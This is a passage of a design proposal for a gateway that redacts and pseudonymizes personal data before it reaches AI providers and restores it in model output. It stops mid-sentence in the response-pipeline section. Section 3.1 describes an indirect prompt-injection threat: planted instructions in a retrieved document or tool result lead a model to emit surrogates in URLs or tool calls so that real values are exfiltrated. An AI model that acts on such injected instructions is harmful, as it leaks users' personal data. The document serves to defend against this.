# Design: local data protection in the gateway (redaction, pseudonymization, DLP)

Status: design proposal (P0a). Not reviewed. No code exists for anything in
this document. Date: 2026-12-08. Revised 2026-12-09 to answer findings of the
W1 AI-assisted pre-review ([w1-ai-prereview.md](../review/w1-ai-prereview.md)):
PR-crypto-design-4 (section 3.5), -5 (section 7.1), -6 (sections 10.3 and
10.4) and PR-arch-3 (section 7.3). Each revision is a proposal pending P0a.
For the cryptographic items the text records the concern and a proposed
direction for the human cryptographic reviewer; it decides nothing.

Revised 2026-12-13 (workstream P0A-R-pseudonymization) for findings PS-01 to
PS-05 of the P0a design review input
([p0a-owner-design-review-2026-12-13.md](../review/p0a-owner-design-review-2026-12-13.md)):
the classification invariant (section 2.3, PS-01), the mapping binding set,
reauthorization at rehydration and the mapping lifecycle state machine
(sections 2.2.5, 2.2.6 and 3.1, PS-02), the seven-step typed response
pipeline with context-safe restoration (section 3.5, PS-03), bounded
streaming and the release invariant with full buffering by default for
`confidential` (sections 3.6 and 7.4, PS-04), and 128-bit identifiers with
collision, concurrency and namespace semantics (sections 2.2.1 and 2.2.2,
PS-05). Section 14 lists the acceptance tests. Each change is a proposal
awaiting human review; the remediation matrix
([P0A_REMEDIATION_MATRIX.md](../review/P0A_REMEDIATION_MATRIX.md)) holds each
finding's evidence, acceptance test and open assumptions. Nothing here is
approved.

Revised 2026-12-24 to answer the AI review of 2026-12-23 (findings F15, F16,
F29, F30, F39, F43, F45, s1-1, s1-7, s1-13, s1-14), which is not a human
review: the alphabet and the failure of the random source (2.2.1), echoed
surrogates (2.2.2), the destinations a mapping was sent to and what a kill
switch does to it (2.2.5, 2.2.6), no transform declassifies `restricted`
(2.3), more events that end an authorization (3.1), tool arguments in the
comparison (3.5), the failure transitions of the release machine (3.6) and the
memory reserved per stream (7.4). Each change is a proposal awaiting human
review.

Revised again on 2026-12-24 to answer the second AI review, of 2026-12-24
(findings P0Ab-1, 3, 4, 6, 8, 9, 14 and 15, with the numbers of its reports,
P0A-r1 and P0A-adv). It is not a human review either, and nothing here is
approved. Changed: the exact value is the key of a mapping (2.2.2), what a
resent history reveals (2.2.3), when a transform lowers a class (2.3), the
final check does not count what was just restored for this sink (3.5, 3.6), one
table for normalisation (4.1), every field in both directions is inspected or
dropped (4.2), a secret detector without a declared bound buffers the whole
response (7.2, 7.4), tool arguments and events in the memory reservation (7.4),
the serialisation of a pinned tool definition (8.2) and a deletion journal
(10.3).

Related designs in the same round: the privacy architecture
([privacy-architecture.md](privacy-architecture.md), which fixes the request
lifecycle, wire compatibility, fail-closed semantics and the confused-deputy
rule at a high level) and the data-in-use policy
([data-policy.md](data-policy.md), which defines classes, categories,
transforms, `rehydrate_to`, taint and velocity limits). This document goes
one level deeper on the transforms and the content inspection that the
gateway applies locally, before data leaves the organisation and before
model output reaches a sink.

## 1. Scope, goals and limits

In scope:

- one-way redaction and reversible, session-scoped pseudonymization;
- streaming rehydration of surrogates in model output;
- content detectors (secrets, PII, financial identifiers, code secrets) and
  how their precision and recall are measured;
- bounded inspection of attachments (PDF, CSV, archives, images);
- streaming DLP on server-sent events (SSE);
- MCP and tool-call inspection, tool allow-lists and tool secret brokering;
- prompt-injection and indirect-exfiltration guardrails;
- RAG and vector-store controls.

Out of scope here: classes and policy syntax (data-policy.md), identity and
egress (privacy-architecture.md), custody and envelope encryption
([vault-and-ledger.md](vault-and-ledger.md) part 1), the audit ledger format
([vault-and-ledger.md](vault-and-ledger.md) part 2), persistent cross-session
tokenization (vault, W2), differential privacy and synthetic evaluation
sandboxes (later research).

What this design cannot do, stated up front:

| Limit | Consequence |
|---|---|
| Detectors are probabilistic | A detector miss never allows anything that provenance would deny. Where an org has declared a detector for a category, a miss leaves the value in data whose class was lowered (section 2.3); that is the org's stated risk. Fail-closed decisions rest on provenance labels and taint (data-policy.md section 4.3). Content detection is a second line |
| Pseudonymization is not anonymization | Context around a surrogate ("the CFO of our Lisbon subsidiary") can identify the person. Surrogates leak equality and frequency within a session. So pseudonymization never declassifies `restricted` data and never applies to credentials (section 2.3, PS-01) |
| The gateway sees plaintext | Local transforms protect against the provider, not against a compromised gateway. The gateway is a high-value target and is hardened as such |
| Model output is attacker-influenced | Any value the gateway puts back into output can be steered by injected instructions. Rehydration is a confused-deputy risk (section 3) |
| Guardrails narrow channels, they do not close them | A model can leak data in plain prose to an authorised reader, by paraphrase, or through hosts on the allow-list. Section 9 lists what is not covered |

## 2. Transforms

The policy decides which transform applies to which class and category
(data-policy.md, `transform`). The gateway implements four kinds:

| Transform | Reversible | Where the mapping lives | Wave |
|---|---|---|---|
| `drop-field` | No | Nowhere | W1 |
| `redact` | No | Nowhere | W1 (default transform) |
| `pseudonymize` | Within one session only | Gateway memory, one session table | W1 late or W2, after G-SEC review |
| `tokenize` | Across sessions | Vault, keyed and persistent | W2, vault design, G-CRYPTO |

### 2.1 One-way redaction

Redaction replaces a detected span with a typed placeholder such as
`[REDACTED:EMAIL]`. Rules:

- The placeholder carries the entity type only. It MUST NOT carry an index
  (`EMAIL_1`, `EMAIL_2`), because an index leaks equality.
- It MUST NOT carry a hash, truncation or "last four digits" of the value. An
  unkeyed hash of a low-entropy value (a phone number, a card number, a name
  from a list) is reversible by dictionary. Showing the last four digits of a
  card number is a policy option only where the org asks for it, and it is
  recorded as a weaker transform.
- Nothing is kept. There is no table, so nothing can be rehydrated.

Redaction is the default because it has no state, no rehydration path and no
confused-deputy risk. The cost is quality: the model loses the ability to
refer to "the same person" across a conversation.

### 2.2 Reversible session-scoped pseudonymization

Pseudonymization replaces each distinct detected value with a surrogate,
keeps the mapping in a session table in gateway memory, and replaces
surrogates in the model's output with the original values when the output
goes to a cleared sink (section 3). Within a session the same value always
gets the same surrogate, so the model can reason about "the same customer".

Surrogates are random strings drawn from a local session table. They are not
computed from the value. The design does not use format-preserving encryption
(FF1, FF3-1) or any keyed function of the value. Such a construction would
make surrogates stable across sessions and would need cryptographic review.
If FPE or any deterministic keyed surrogate is ever proposed, it is
**G-CRYPTO (proposal, not approved)**.

The generation of random surrogates (randomness source, length, collision
handling) is itself listed as **G-CRYPTO (proposal, not approved)** in
privacy-architecture.md section 16, and this design keeps that gate.

#### 2.2.1 Surrogate formats

Two styles exist. The default is the tagged style.

**Tagged surrogates (default).** A surrogate is a delimited token with a
type and a random identifier, for example `⟦EMAIL·k7f3q2m5⟧`:

- an opening and closing delimiter chosen to be rare in real text (exact
  characters to choose by testing against models; plain ASCII
  `[[EMAIL_k7f3q2m5]]` is the fallback);
- the entity type, so the model knows what kind of value it is;
- a random identifier of 128 random bits (PS-05), written in the base32
  alphabet of RFC 4648 section 6 in lower case (`a` to `z` and `2` to `7`),
  without padding. 26 characters carry 130 bits; the 2 spare bits, the last
  ones, are zero, and a string in which they are not is not a surrogate (F30).
  So each identifier has exactly one spelling.

Security property (part of the G-CRYPTO item below): surrogates are sent to
the provider, so they are **public identifiers, not secrets and not
authentication tokens** (PS-05). The design never relies on them being
unguessable, and holding a surrogate grants nothing: rehydration is decided
by the mapping's binding set and a fresh authorization (sections 2.2.5 and
3.1), never by possession of the string. The property that matters is a
negligible chance of accidental collision with model output, user text or
another live surrogate. Identifiers are drawn from the operating system's
CSPRNG (through the `getrandom` crate) with **128 random bits** per
identifier (the 8-character example above has only 40 bits, 5 per character,
and is illustrative). The review input preferred 128 bits over the earlier 64-bit
minimum; a shorter identifier needs measured tokenization results (how
models copy long identifiers, section 5.3) and is a G-CRYPTO decision, not a
deployment setting.

**When the random source fails (F30).** If `getrandom` returns an error, no
surrogate is minted: the value is redacted, or the request is denied in
`fail-closed` scopes. There is no fallback generator. With 128 random bits a
redraw because of a collision practically never happens, so two collisions in a
row for one value are treated as a broken random source: minting stops on that
replica, new values are redacted or denied, and an alarm is raised. Seeding from
the time, the process id or a fixed value is not allowed anywhere in the path,
and a source check looks for it.

The confused-deputy protection rests on the binding,
session, principal and sink rules of sections 2.2.5 and 3.1, never on the
identifier.

Tagged surrogates cannot be mistaken for real values. They do not pass
validation in other systems (an email field, a payment API). They make
rehydration matching exact and cheap. The cost: some prompts need the value's
shape (for example "format this as a phone number"), and some models rewrite
unfamiliar tokens.

**Format-shaped surrogates (opt-in per entity type).** Where the model needs
the shape, the surrogate looks like the type but comes from a range that
cannot belong to a real entity:

| Entity type | Format-shaped surrogate source | Notes |
|---|---|---|
| Email address | Random local part at a `.invalid` domain (RFC 2606 reserves the `.test`, `.example`, `.invalid` and `.localhost` TLDs and the names `example.com`, `example.net` and `example.org`; only `.invalid` is used) | Cannot be delivered |
| IPv4 / IPv6 address | Documentation ranges (RFC 5737: `192.0.2.0/24`, `198.51.100.0/24`, `203.0.113.0/24`; RFC 3849: `2001:db8::/32`) | Only 768 IPv4 values per session before reuse; fall back to tagged |
| Phone number | Ranges reserved for fiction where a country has them (for example the North American `555-01xx` block, reference to confirm per country) | Small ranges; fall back to tagged when exhausted |
| Payment card number | Random digits with a deliberately wrong Luhn check digit and an issuer prefix not used by real cards (prefix choice to confirm) | MUST fail Luhn, so it fails standard validation. A model may "correct" the check digit, which causes a silent rehydration miss; fidelity fixtures count this (section 5.3) |
| IBAN | Correct country and length, deliberately wrong ISO 7064 mod-97 check digits | MUST fail the check |
| Person name, address, free-text identifiers | Tagged only | Synthetic names collide with real people |
| Secrets and credentials | Never pseudonymized, never tokenized | Always denied in a request (`aegisq.credential-egress`), also when the value could be removed; redacted in a response or tool result (section 4.1); never reversible (section 2.3, PS-01) |

Format-shaped surrogates have two known risks, which is why they are opt-in:
they can collide with a real value elsewhere in the conversation, and a
downstream system with weak validation can accept them. The table chooses
reserved or check-digit-failing ranges to reduce both, not to remove them.
Documentation ranges such as `192.0.2.0/24` and `555-01xx` also appear in
real documentation, tests and configuration, so a real value equal to a
live format-shaped surrogate can arrive later in the session.

**Format-shaped surrogates are never rehydrated in the MVP (normative;
threat rows P34, G17).** Only tagged surrogates are rehydrated. A
format-shaped surrogate stays in the output as is. If rehydration of
format-shaped surrogates is ever enabled, every later input and output of
the session MUST be checked against the live format-shaped surrogates, and a
surrogate that also occurs as real text is retired (no longer rehydrated)
from that point.

#### 2.2.2 Collisions, namespaces and concurrency (PS-05)

**Namespace.** A mapping lives in exactly one namespace, the key of its
session table: (tenant, project or workspace, session ID), with the rest of
the binding set of section 2.2.5 checked on every use. A lookup never leaves
its namespace. A surrogate string that is not in the namespace of the
request being processed is plain text, whatever its form.

**Within a namespace, uniqueness is enforced, not probable.** A surrogate
MUST NOT equal any string that occurs in the session's inputs, MUST NOT equal
another surrogate of the namespace in any state (live, suspended or retired,
section 2.2.6), and MUST NOT equal a retired identifier. On generation, the
gateway checks the candidate against the session table, its retired
identifiers and the current request text, and redraws on a match. A real
value equal to a live surrogate can also arrive in a later turn. Each later
turn therefore checks its inputs against the live surrogates. What a match
means depends on whether the gateway has already issued that surrogate (F29):

- **An issued tagged surrogate is an echo, not a collision.** Chat clients send
  the whole conversation again on every turn, so a surrogate that stayed in an
  earlier answer comes back as input. "Issued" means that the gateway itself
  put this string into a request to a provider or into a response of this
  namespace. The string stays as it is, the mapping keeps its state, and the
  echo grants nothing: a restoration still needs every condition of section
  3.1. The earlier rule, which retired the mapping, ended rehydration at the
  second turn of an ordinary conversation, and let anyone who had seen a
  surrogate switch it off by typing it.
- **Everything else is a collision.** This covers a format-shaped surrogate
  that occurs as input, because its form cannot show where it came from, and a
  tagged candidate that was drawn and not yet issued. The input string is
  treated as user data: the mapping is retired (no longer rehydrated) and the
  value gets a new surrogate if it is still to be pseudonymized.

**Across namespaces, collisions are possible and harmless.** Two namespaces
draw independently, so the same identifier can occur in both. The
probability that any two of n identifiers drawn with b random bits are
equal is approximately n(n-1)/2^(b+1). With b = 128: n = 2^32 identifiers
minted over the life of a deployment gives about 2^-65; a full session of
10,000 identifiers gives about 1.5 x 10^-31. Such a collision has no effect,
because a lookup never leaves its namespace. The earlier wording, that
surrogates from two sessions "never match", was absolute and is replaced by
this statement: negligible collision probability, plus enforced namespace
isolation.

**Model output.** A model may produce a string equal to a tagged surrogate
of the namespace on its own; with 128 random bits this is negligible, and a
match still passes the authorization of section 3.1 before anything is
restored.

**Concurrency (normative, G-SEC).** One session can have several requests
in flight (parallel tool calls, two browser tabs, retries). Operations on a
namespace are linearizable:

- Minting is insert-if-absent on the **exact original value** (P0Ab-4): the
  key is the entity type and the sequence of Unicode code points as received,
  before any normalisation. Two concurrent requests that carry the same value
  get the same surrogate, and two concurrent draws of the same identifier cannot
  both be inserted. Two values that differ in any code point get different
  surrogates, also when they look alike, differ in case only or are equal after
  the normalisation of section 4.1. The normalised text decides what a detector
  finds; it never decides which mapping is used. The earlier text used "the
  canonical form" and did not define it. Under any folding, a lookalike
  address that an attacker puts into a document would share the surrogate of the
  genuine one, and one of the two would be restored in place of the other. The
  price is stated: a model sees two spellings of one address as two entities.
  With the option "fresh surrogate per occurrence" (section 2.2.3) the key
  also contains the request and the position of the occurrence, so that a retry
  of the same request finds its mappings again and nothing else does.
- A state change of a mapping (suspend, retire, revoke, expire, section
  2.2.6) and the namespace's authorization epoch (section 3.1) are updated
  atomically with respect to rehydration: a restoration reads one consistent
  snapshot of the mapping, its state and the epoch, and an epoch change after
  that snapshot sends the restoration back through reauthorization before
  release (section 3.6).
- A request never sees a mapping that a concurrent request minted for a
  different namespace, and bounds (section 2.2.4) are counted atomically, so
  concurrent requests cannot together exceed them.
- A replica restart or loss drops the namespace (no replication); in-flight
  streams on it then rehydrate nothing further.

#### 2.2.3 Equality and frequency leakage

Consistent surrogates are needed for coherent answers. They also tell the
provider that two mentions refer to the same value and how often each value
occurs. Within one session this is accepted. Across sessions the surrogates
themselves give no link, because each session draws fresh random ones.
**The text around them does (adv-21).** Most chat clients send the whole
conversation again. If one does so in a new session, the provider receives the
same text with other surrogates, or with the old surrogate strings beside new
ones, and can match the two. A new session is therefore no protection against a
provider that wants to link, and this design does not claim it. In scopes where
the link matters, the client has to start without the old history. Whether the
gateway should also replace well-formed surrogates that are not in the namespace
is open (section 12, decision 9). Options the policy can choose per category:

| Option | Equality within session | Coherence |
|---|---|---|
| Consistent per session (default) | Leaked | Good |
| Fresh surrogate per occurrence (the minting key contains the occurrence, section 2.2.2) | Hidden | Poor: the model cannot tell mentions apart or together |
| Redact | Hidden | None |

Because of this leakage, and because context identifies people,
pseudonymization never declassifies `restricted` data. This is an invariant
of the first release, not a recommendation (section 2.3, PS-01;
data-policy.md section 5.3).

#### 2.2.4 Session table: lifetime and storage

| Property | Rule |
|---|---|
| Location | Process memory of one gateway replica. Never written to disk, the audit log, metrics, traces or crash reports |
| Key | The namespace (tenant, project or workspace, session ID) of section 2.2.2; every use also checks the rest of the binding set (section 2.2.5). The session ID is minted by the gateway and bound to the authenticated principal: at least 128 bits from the CSPRNG, opaque, always checked against the authenticated principal, never sufficient on its own to authorise anything, and never logged in clear. A client-supplied session ID is accepted only if it is already bound to the same principal |
| Contents | Original value, its class and categories, the surrogate, the binding set (section 2.2.5), the mapping's state (section 2.2.6), the minting request's ID |
| Bounds | Maximum entries and bytes per session and per replica (starting values to measure: 10,000 entries and 4 MiB per session). On reaching a bound, further values are redacted, not pseudonymized, or the request is denied in fail-closed scopes. `max_distinct_entities` in data-policy.md section 9.1 is counted in the shared store, not from this table: the first use of a mapping within the limit's window adds one there |
| Lifetime | An idle timeout and an absolute maximum (starting values: 30 minutes idle, 24 hours absolute), and explicit end of session. On expiry the table is dropped |
| Erasure | Values are overwritten on drop (best effort; it does not reach copies made by the allocator, the kernel or swap). Deployments SHOULD disable core dumps and swap for gateway processes |
| Replication | None. Rehydration needs session affinity. Replica loss or restart loses the table, so surrogates stay as surrogates in later output. That failure is safe for confidentiality and visible to users |

A per-replica table is a deliberate choice. A shared table (a cache cluster)
would put every live original value of every session in one more system.
That is deferred and would need its own design and review.

#### 2.2.5 The binding set of a mapping (PS-02)

A mapping is bound at minting to everything its later use depends on. The
binding set is stored with the mapping, is never sent to the provider, and
is never written to a log, metric or decision record (the decision record
carries rule ids and counts only, as before).

| Binding | Value at minting | Checked at rehydration |
|---|---|---|
| Tenant | The tenant of the authenticated request | Equal |
| Project or workspace | The scope of the request | Equal |
| Session | The gateway-minted session ID (section 2.2.4) | Equal; the session is open |
| Workload identity | The authenticated workload (SPIFFE ID or OIDC workload subject, privacy-architecture.md section 6) | Equal, and the identity is still valid (not expired, not revoked) |
| Effective user | The end user the workload acts for, with the delegation chain when there is one | Equal, and the user assertion is still valid |
| Authorized sinks and purpose | The sinks the minting rule's `rehydrate_to` lists, and the operation (for example `llm.chat`) | The receiving sink is in the list and the operation is the same |
| Destinations it was sent to | The declared destinations whose requests carried the surrogate; empty at minting, extended before each send (s1-13) | The response being restored comes from one of them, and none of them is under a kill switch |
| Policy version | The SHA-256 of the effective policy bundle and the id of the rule that minted the mapping | Equal; or, if the bundle changed, the rehydration decision is evaluated again under the current bundle and must still allow it |
| Original class and categories | Before any transform (data-policy.md section 5.3) | The sink is cleared for them under the current bundle |
| Expiry | Idle and absolute limits (section 2.2.4) | Not passed |

A missing or unreadable binding is a failed check. The binding set is the
input of reauthorization (section 3.1); it does not replace it: equality of
the bindings is necessary, and the current policy must also allow the
restoration.

#### 2.2.6 Mapping lifecycle state machine (PS-02, PS-05)

Each mapping is in exactly one state. Only `active` mappings are restored,
and only after reauthorization (section 3.1) succeeds for the occurrence at
hand.

```text
                 mint (insert-if-absent, section 2.2.2)
                                |
                                v
   reauthorization allows +-> active --- collision (not an echo) -> retired
            +-------------|     |        (section 2.2.2)              |
            |                   | epoch change (policy, kill          |
            |                   | switch, identity, token)            |
            |                   v                                     |
            +-------------- suspended                                 |
                                | reauthorization denies              |
                                v                                     |
   session end, principal   revoked  <---- (from active, suspended,   |
   or token revoked, kill       |           retired)                  |
   switch, erasure ------------>|                                     |
                                |       expired <-- idle or absolute  |
                                |          |        limit (from active,
                                v          v        suspended, retired)
                       dropped (namespace drop; values overwritten,
                                best effort)
```

| State | Restored? | Entered by | Left by |
|---|---|---|---|
| `active` | Yes, after reauthorization of each occurrence | Minting | An epoch change (to `suspended`), a collision that is not an echo (to `retired`), expiry, revocation |
| `suspended` | No; held text keeps the surrogate form until reauthorization ends | An authorization epoch change of the namespace (section 3.1): a new policy bundle, a raised taint, the end of a waiver, a credential or identity change | Reauthorization allows (to `active`) or denies (to `revoked`) |
| `retired` | Never again | A collision that is not an echo (section 2.2.2) | Expiry or revocation; the identifier stays reserved until the namespace is dropped, so it is never reissued |
| `expired` | No | Idle or absolute limit | Drop with the namespace |
| `revoked` | No | Session end, a revoked principal or token, a kill switch for the destination, an erasure request, a denied reauthorization | Drop |
| `dropped` | No | Namespace drop | (final) |

**Kill switches (s1-13).** Setting a kill switch for a destination, a principal
or the tenant revokes every mapping that was sent to that destination or belongs
to that principal or tenant, in every state; mappings that were never sent there
are only `suspended` and reauthorized. Clearing a kill switch changes no
mapping: `revoked` is final, and a later request mints a new surrogate. If the
replica cannot read the namespace's state or the epoch, it treats every mapping
as `suspended` and restores nothing.

Transitions are linearizable per namespace (section 2.2.2). No transition
leads back to `active` from `retired`, `expired`, `revoked` or `dropped`.
A replica restart drops every namespace it held.

### 2.3 What a transform may do to a class (PS-01, normative)

Pseudonymization is not anonymization. The rules in bold below, and the
"further rules" after the table, are invariants of the first release that
enables `pseudonymize`: a policy cannot relax them, and the gateway enforces
them even if a policy file says otherwise (the policy parser refuses such a
file, data-policy.md section 5.3). The other cells are defaults of the
first release; an org changes them only in words in its org file, and
`policy lint` must warn about every such change (a lint requirement on the
change that accepts `pseudonymize`; today's lint warns only about
`restricted` declassification). The policy engine in the command-line tool enforces
the `restricted` rule for every transform since 2026-12-24; a class that lists
`redact` is still accepted, with a lint warning and no effect (data-policy.md
section 5.3).

| Class or category | What may reach a conventional external inference destination (a declared `llm` or `embedding` destination with `tee = "none"`) |
|---|---|
| `public` | What the destination policy allows |
| `internal` | Only declared, approved destinations whose flows allow it |
| `confidential` | Only with an explicit transform flow and a destination policy that allow it. A transform lowers the class for the destination check only where the flow sets `declassifies_to`, the class's `declassifiable_by` lists the transform kind, and a transform acts on every category of every part, by dropping the field or through a detector that the org declared for that category (P0Ab-1; data-policy.md section 5.3, step 6). Otherwise the request is denied. It is never implied |
| `restricted` | Nothing by default: restricted data goes only to `internal-model` destinations (and, after P2, to attested destinations with `tee = "required"`). **No transform, and pseudonymization in particular, declassifies `restricted`.** An org that lifts this default names the destinations in its org file, and even then no transform lowers the class. This includes `redact` and `drop-field`: whether `redact` may ever do so is an open decision of the owner (data-policy.md section 15, decision 6), and until it is taken the answer is no (F43, s1-1) |
| `credentials` (any class) | Denied (`aegisq.credential-egress`), also when the value could be removed (adv-20). **Never reversibly pseudonymized and never tokenized**: no mapping is ever created for a credential, so no credential can be restored into output |

Further rules:

- **A DLP pass alone never lowers a class.** Detectors only raise a class
  and add categories (data-policy.md section 4.3). A detector that finds
  nothing in a part, or a redaction that removed every match it found,
  leaves the part's class as provenance set it.
- **What was found does not decide whether a class is lowered (P0Ab-1).** W1 has
  no detector for names and postal addresses (section 4.1). A list of names
  labelled `pii` passes every W1 detector without a hit, and one e-mail address
  in it would change nothing about the names. So the condition asks for a
  declared detector or a field drop for every category of the part, not for a
  hit, and unknown means not lowered. If a declared detector did not run to its
  end over the whole part, the transform failed and the request is denied.
- **Two flows that require the same transform** act on the union of their
  categories and restore only into sinks that both allow (P0Ab-7; data-policy.md
  section 5.3, step 6). The mapping's authorized sinks (section 2.2.5) are that
  intersection.
- **The original class travels with the data.** Taint, audit, sink
  clearance at rehydration and later tool calls use the class before the
  transform (data-policy.md section 5.3); only the current request's
  destination check uses `declassifies_to`.
- **Uninspectable content stays `restricted`** in enforcing modes (section
  6.3), so pseudonymization cannot lower its class either.

## 3. Rehydration

### 3.1 The confused-deputy rule

Model output is attacker-influenced. A retrieved document or tool result can
instruct the model to print a surrogate somewhere useful to an attacker: in a
URL, in a tool call, or in text sent to a different user. Rehydration MUST
happen only when all of the following hold:

1. **Same namespace, same bindings.** The surrogate was minted in this
   namespace (tenant, project, session), and the request's workload
   identity, effective user, sink and operation equal the mapping's binding
   set (section 2.2.5). A surrogate string from another namespace, from
   another principal, or that the gateway never minted is plain text. The
   mapping is `active` (section 2.2.6).
2. **Cleared sink.** The sink that receives the rehydrated value is listed in
   the rule's `rehydrate_to` and is cleared for the original value's class
   and categories. The default sink list is "the calling principal's response
   body". Tool arguments, logs and other principals are not cleared unless a
   rule says so. **Agent principals (normative; threat rows P33, G16):** when
   the calling principal is an agent that runs tools itself, outside the
   gateway, its response body is not a controlled sink, because rehydrated
   values flow on into tools the gateway never sees. `rehydrate_to =
   principal` is therefore allowed for an agent principal only when that
   agent's tool calls are routed through the gateway's MCP proxy. Otherwise
   the agent's response is treated as an egress sink with its own clearance,
   set in policy (default: `internal`). Human-facing applications are not
   affected.
3. **Not inside a URL.** A surrogate inside a URL, a markdown link or image
   target, an HTML attribute, or a query parameter is never rehydrated,
   whatever the sink. This removes the simplest exfiltration path (section 9).
4. **Exact match.** The output contains the minted, tagged surrogate exactly.
   Format-shaped surrogates are not rehydrated in the MVP (section 2.2.1).
5. **Authorized now, not only at minting (PS-02).** Rehydration is an
   authorization decision of its own, made when the value would be restored,
   under the current policy bundle, the current identity of the workload and
   user, the current kill-switch state and the current session taint:
   the sink must be cleared for the mapping's original class and categories,
   the rule that permits restoring into that sink must still exist, and the
   identity and user assertion must still be valid. The decision made when
   the surrogate was minted is never reused as the authorization to restore
   it. If the policy bundle changed since minting, the decision is evaluated
   again under the new bundle; a policy that no longer allows it leaves the
   surrogate in place.

When any condition fails, the surrogate stays in the output and the audit
record counts it (count only, no value).

**Revocation during a streaming response (normative, PS-02).** Each
namespace has an *authorization epoch*, a counter that is incremented by any
event that can withdraw an authorization: a new policy bundle, a kill-switch
change for the destination or principal, the revocation or expiry of the
workload identity, the user assertion or a delegated token, a rise of the
session's taint or the principal's floor, the expiry or retirement of the
mapping itself, the end of a waiver (`until`) or of a destination's review
(`review_by`) on which the decision rests, the end of the session, and an
erasure request (F39, s1-14). The times are known when the decision is made, so
the gateway also stores the earliest of them with the authorization and treats
its passing as an epoch change; no event has to arrive for it. Every restoration records the epoch it was
authorized under (section 3.6). Before each release of held text that
contains a restored value, the gateway compares that epoch with the current
one; if it changed, every mapping of the namespace is `suspended` and the
held restorations are reauthorized under the new state before anything more
is released. A denied reauthorization reverts the held occurrences to the
surrogate form (and revokes the mapping); in a `fail-closed` scope the stream
then halts under section 7.3. Text already released before the epoch changed
cannot be recalled; the decision record notes that the revocation arrived
mid-stream (flag only). The original authorization never stays valid for the
rest of a stream that was authorized before the revocation.

In a deployment with several replicas, an epoch change reaches replicas at
different times. A replica rehydrates only under an epoch it has confirmed
with the authoritative source within a maximum authorization age (starting
value 30 seconds, to measure); when it cannot confirm, it rehydrates nothing
(the surrogates stay) and, in `fail-closed` scopes, denies. The design does
not promise instant global revocation; it bounds the window by that age.

### 3.2 Model-mangled surrogates

Models change tokens: case (`EMAIL` to `Email`), spacing, dropped
delimiters, partial copies, translation of the type word, or merging two
surrogates. The MVP does exact matching only. A miss leaves a surrogate in
the output; it never puts the wrong value in.

Fuzzy matching (case-insensitive tags, tolerant delimiters, edit distance on
the identifier) would raise the hit rate and widen the confused-deputy
surface: an attacker who can make the model emit near-surrogates gets more
chances to trigger rehydration. Any fuzzy rule is a **G-SEC** decision and
needs measurement first (section 5.3 measures the mangle rate per model).

### 3.3 Streaming rehydration (SSE)

Providers stream output as SSE events. A surrogate can be split across
events (`⟦EMA` in one event, `IL·k7f3q2m5⟧` in the next). The gateway keeps
one buffer per text stream (per choice in OpenAI Chat Completions, per
content block in Anthropic Messages):

- The matcher is a multi-pattern automaton over the live surrogates of the
  session (Aho-Corasick style).
- After each event, the gateway releases all text that cannot be the start of
  a live surrogate, and holds back only the longest suffix that is a prefix
  of some live surrogate. With tagged surrogates this suffix is empty unless
  the text ends inside an opening delimiter, so the usual delay is zero.
- The hold-back is bounded by the longest live surrogate by construction. If
  the buffer would ever exceed that bound, that is a bug: the stream is
  treated as an internal error (deny in enforcing modes,
  privacy-architecture.md section 9).
- At end of stream, held text is flushed unchanged, subject to the release
  invariant and the end-of-stream rules of sections 3.6 and 7.4.

Tool-call arguments stream as partial JSON fragments. They are not
rehydrated or released piecemeal. The gateway buffers each tool call's
arguments whole (bounded, starting value 64 KiB), inspects them, and then
releases them (section 8).

### 3.4 Surrogates that reach tools and MCP servers

When the model proposes a tool call whose arguments contain surrogates:

| Tool's clearance | Gateway action |
|---|---|
| Cleared for the original class, and the rule's `rehydrate_to` lists this tool | Rehydrate in the arguments, then apply the tool's own checks (section 8) |
| Not cleared, but the tool works with opaque identifiers | Pass the surrogate unchanged. The tool sees a meaningless token |
| Not cleared, and a surrogate there is useless or harmful (for example an email-sending tool) | Deny the tool call |

Tool results come back into the model's context. If a result contains an
original value already in the session table, code point for code point, the
gateway replaces it with the existing surrogate, so the model sees one
consistent token. A value that differs in any code point is a new value. New values
found in tool results are detected and pseudonymized or redacted under the
same rules as user input.

### 3.5 The typed response pipeline (normative, G-SEC; PS-03)

Restoring an original value into model output is a substitution into text
whose syntax the gateway does not control. Without a guarantee that the
substitution cannot change the surrounding syntax, a restored value can
close a construct and open another (a value containing `](` or `<`), end up
inside a URL the client autolinks, or turn into active content. The review
input calls this a critical design blocker. Each response, and each tool
call's arguments once buffered whole, therefore passes these seven steps in
this order, and nothing reaches the client that has not passed all seven:

1. **Parse into a typed structure**, on the **surrogate form** of the text
   (as received from the provider), with the grammar of the receiving sink's
   renderer (below). The result is a tree of typed nodes: plain-text runs,
   code spans and blocks, emphasis and other inline markup, links and their
   targets, images and their targets, raw HTML, bare URLs (with the client's
   autolink rules), and proposed tool calls with their arguments parsed
   against the pinned schema (section 8.2). Output that does not parse under
   the bounds of section 7.4 is a parse failure: deny in enforcing modes.
2. **Inspect links, markup and proposed tool calls** on that tree: the
   exfiltration guardrails of section 9 (image and link allow-lists, query
   strings, HTML and `data:` URIs, bare URLs) and the tool clearance and
   argument checks of section 8. Neutralisation rewrites nodes in the tree,
   never the raw text.
3. **Reauthorize each replacement.** For every surrogate occurrence, check
   the five conditions of section 3.1 for that occurrence: binding set and
   state, sink clearance under the current policy, exact match, and its
   position. An occurrence is a candidate only if it lies inside a
   plain-text node that step 2 left in place, and only when the characters
   on both sides of it are URL-terminating boundaries in the renderer's
   grammar (start or end of the node, whitespace, or a character the
   client's autolinker stops at). Never inside a URL, link, image, attribute,
   raw HTML, or a code span or block of a rendering sink. Each candidate
   records the authorization epoch it was checked under (section 3.1).
4. **Restore with context-safe encoding.** The original value is placed as
   the content of its plain-text node and serialised with the escaping of
   that node's context, never spliced into the raw text: for Markdown, every
   character that the renderer's grammar treats as markup or as an autolink
   trigger is escaped; for HTML text, the HTML character references for `&`,
   `<`, `>`, `"` and `'`; inside a JSON string (tool arguments, structured
   output), JSON string escaping (RFC 8259 section 7). A value that contains
   a character that cannot be represented safely in its context (a line
   break in a table cell or heading, a C0 or C1 control character, a Unicode
   bidirectional control, NUL) is not restored: the occurrence keeps its
   surrogate.
5. **Reparse and validate.** The restored output is parsed again with the
   same grammar and the same bounds, and the new tree is compared with the
   tree of step 2: it must have the same nodes, the same kinds, the same
   link and image targets and the same tool calls, and may differ only in the
   content of the restored plain-text nodes and, for a tool cleared under
   section 3.4, inside the string values in which step 4 restored a surrogate.
   For those, the names, the structure, the types and every other value are the
   same, and the arguments are checked again against the pinned schema and the
   rules of section 8 on the restored form (F39: the earlier text asked for
   identical arguments, which no restored argument could meet). Restoring into
   tool arguments is not part of the first release, whose only sink is
   structured plain text; there the arguments are identical. Any other
   difference (a new link or autolink, a node that changed kind, a merged or
